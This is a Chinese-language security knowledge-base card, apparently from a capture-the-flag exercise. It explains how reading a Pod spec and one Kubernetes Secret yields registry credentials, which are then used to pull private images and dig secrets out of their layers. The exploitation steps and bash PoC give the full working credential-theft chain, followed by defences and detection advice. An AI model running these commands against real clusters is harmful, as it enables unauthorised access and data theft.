---
id: cloud-container-k8s-imagepullsecrets-dockerconfigjson-image-dump
title: K8s imagePullSecrets 凭据窃取：按 Pod spec 中的 Secret 名读 dockerconfigjson，登录私有仓库拉镜像挖层内秘密
type: scenario
domain: cloud
path: cloud/container
technique: k8s-imagepullsecrets-registry-credential-image-dump
tags:
- kubernetes
- k8s
- imagepullsecrets
- dockerconfigjson
- registry
- secret
- credential
- crane
- image-layer
- rbac
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-11'
updated: '2026-12-11'
verification:
  verified_by: V1069
  verified_at: '2026-12-11T14:59:29+08:00'
  notes: 已对照原文与6张截图核对：Challenge2流程（auth can-i --list显示无list、get pods -o yaml读出imagePullSecrets名、按名get secret、base64解码dockerconfigjson、crane login+pull、解层找flag）与卡片一致；卡片用占位符未含原文真实令牌/flag；跳过Challenge1（既有已验证卡cloud-k8s-k8s-rbac-secret-read）与Challenge3（既有已验证卡cloud-container-image-config-history-secret-leak的验证记录即本挑战同场景，且IMDS环节由cloud-k8s-eks-node-role-get-token-privesc覆盖）理由成立
url: /docs/cloud/container/cloud-container-k8s-imagepullsecrets-dockerconfigjson-image-dump/
draft: false
kb_aliases:
- imagePullSecrets 凭据泄露
- dockerconfigjson 读取
- 私有镜像仓库凭据窃取
- 拉取私有镜像找秘密
- registry pull secret
- 按名 get Secret
---

## 一句话结论

Kubernetes 的 Pod spec 会明文列出拉取私有镜像所用的 `imagePullSecrets` 名称；当当前身份拥有 secrets 的 `get`（哪怕没有 `list`）时，按这个名字读出 Secret 并 base64 解码 `.dockerconfigjson` 即得到 registry 用户名与令牌，随后用 crane/docker 登录并拉取私有镜像，从镜像层或配置中取出硬编码凭据、业务数据等。

## 原理

- `PodSpec.imagePullSecrets` 是一个 Secret 名称列表，引用同 namespace 下 `kubernetes.io/dockerconfigjson`（或 dockercfg）类型的 Secret；ServiceAccount 对象上也可以设置 imagePullSecrets。任何能 `get`/`list` pods 的主体都能直接读到镜像引用（registry/repo）和这些 Secret 名称。
- Secret 的 data 字段只是 base64 编码而非加密；`.dockerconfigjson` 解码后形如 `{"auths":{"<registry>":{"auth":"<base64(user:token)>"}}}`，`auth` 再解码即用户名/密码或 Personal Access Token。
- RBAC 中 `get` 与 `list` 是不同 verb：没有 `list` 无法枚举全部 Secret，但只要知道名称（从 Pod spec 获取）就能 `get` 单个 Secret 对象，最小读权限也会失效。
- 拿到仓库凭据后可对凭据授权的 registry/namespace 执行 pull。镜像由 manifest、config、layers 组成；层 tar 包是完整文件系统视图，config 的 `history` 记录构建命令。构建后删除的文件仍可从旧层恢复（whiteout 只影响联合挂载视图）。
- 该路径之所以常见：私有仓库场景必然存在 imagePullSecrets，且很多集群长期复用同一张 registry 凭据；名字暴露 + 单个 get 权限即可把仓库凭据外带，镜像内容又常含配置文件、内置密钥或业务数据。

## 触发条件

- 当前 K8s 身份可读取 Pod 定义（`pods` 的 get/list，只读监控角色常见）。
- 该身份在目标 namespace 对 `secrets` 有 `get`（或直接有 `list`，则可跳过 Pod spec 枚举）。
- 目标 Pod 使用 imagePullSecrets 引用私有仓库 Secret，Secret 存在且凭据仍有效、对镜像有 pull 权限。
- 若 imagePullSecrets 配在 ServiceAccount 上，需要能 `get` serviceaccounts；若集群使用工作负载身份（IRSA/Pod Identity/Workload Identity）直连仓库而不落 dockerconfigjson，则不适用。

## 利用步骤

1. `kubectl auth can-i --list` 确认 `pods` 的 get/list 与 `secrets` 的 get/list。
2. `kubectl get pods -o yaml` 查看 `image:` 与 `imagePullSecrets: - name: <secret>`。
3. `kubectl get secret <secret> -o yaml` 读出 `.dockerconfigjson`，base64 解码得到 `auths`；再解码 `auth` 得到 `user:token`。
4. `crane auth login <registry> -u <user> -p <token>`（或无 docker 时的等价客户端）。
5. `crane pull <registry>/<repo>:<tag> image.tar` 并解包；用 `crane config` 查看 history/Env，或在层文件系统中检索凭据与业务数据。
6. 用镜像内发现的凭据或仓库权限横向到制品库、源码仓库、云 API。

## PoC

```bash
kubectl auth can-i --list
kubectl get pods -o yaml | grep -B2 -A3 imagePullSecrets

# 按名读取 dockerconfigjson 类型的 Secret
kubectl get secret registry-pull-secrets-xxxx -o jsonpath='{.data.\.dockerconfigjson}' | base64 -d
# {"auths":{"index.docker.io/v1/":{"auth":"<base64(user:token)>"}}}
echo '<base64(user:token)>' | base64 -d    # user:token

# 登录并拉取私有镜像
crane auth login index.docker.io -u <user> -p <token>
crane pull <registry>/<repo>:<tag> image.tar

# 解包层并检索敏感信息
mkdir img && tar xf image.tar -C img
for l in img/*.tar.gz; do tar xzf "$l" -C img/root 2>/dev/null; done
grep -rEi 'token|password|secret|access_key' img/root 2>/dev/null | head
```

## 变体与关联

- 变体：imagePullSecrets 配置在 ServiceAccount 上时，先 `kubectl get sa -o yaml` 取名称再读 Secret。
- 变体：凭据来源为云厂商短期令牌时走别的入口——EKS 节点角色经 IMDS 后用 `aws ecr get-login-password`、Azure ACR 管理员凭据、GCR 服务账号 JSON 等。
- 关联：[[cloud-k8s-k8s-rbac-secret-read]]（通用 get/list secrets 读取凭据；本卡是其 imagePullSecrets 定向变体）、[[cloud-container-image-config-history-secret-leak]]（拿到 pull 凭据后从镜像 config/history 挖构建期秘密）、[[cloud-container-docker-registry-v2-unauth-catalog-image-secret-dump]]（无需凭据的 registry 未授权面）、[[cloud-container-azure-acr-admin-credential-registry-enum-image-secret]]（ACR 凭据枚举路径）。
- 边界：RBAC 用 resourceNames 限定到具体 Secret 且不含该拉取凭据、或 Secret 本身不可读时，该链不成立；镜像签名/摘要校验不影响读取行为本身。

## 检测与防御

- RBAC：不给业务/监控 ServiceAccount 授予无限制的 secrets get/list；确需时用 resourceNames 限定到单个 Secret；定期审计非控制器主体对 secrets 的 get。
- 凭据：用短期注册表令牌或工作负载身份（IRSA、EKS Pod Identity、Workload Identity）替代长期 dockerconfigjson；定期轮换 PAT，仓库权限收敛到所需 repo 的 pull。
- 镜像：构建期用 BuildKit `--secret` 注入凭据，避免写入层或 history；发布前做镜像 secret 扫描；私有镜像不存放业务敏感数据。
- 检测：K8s audit 中 pods 读取后紧接 secrets get 的非预期主体与来源 IP；registry 侧出现异常登录/拉取来源与 `crane`、`docker` 客户端特征；Pod spec 与 Secret 名称出现在同一审计会话中。
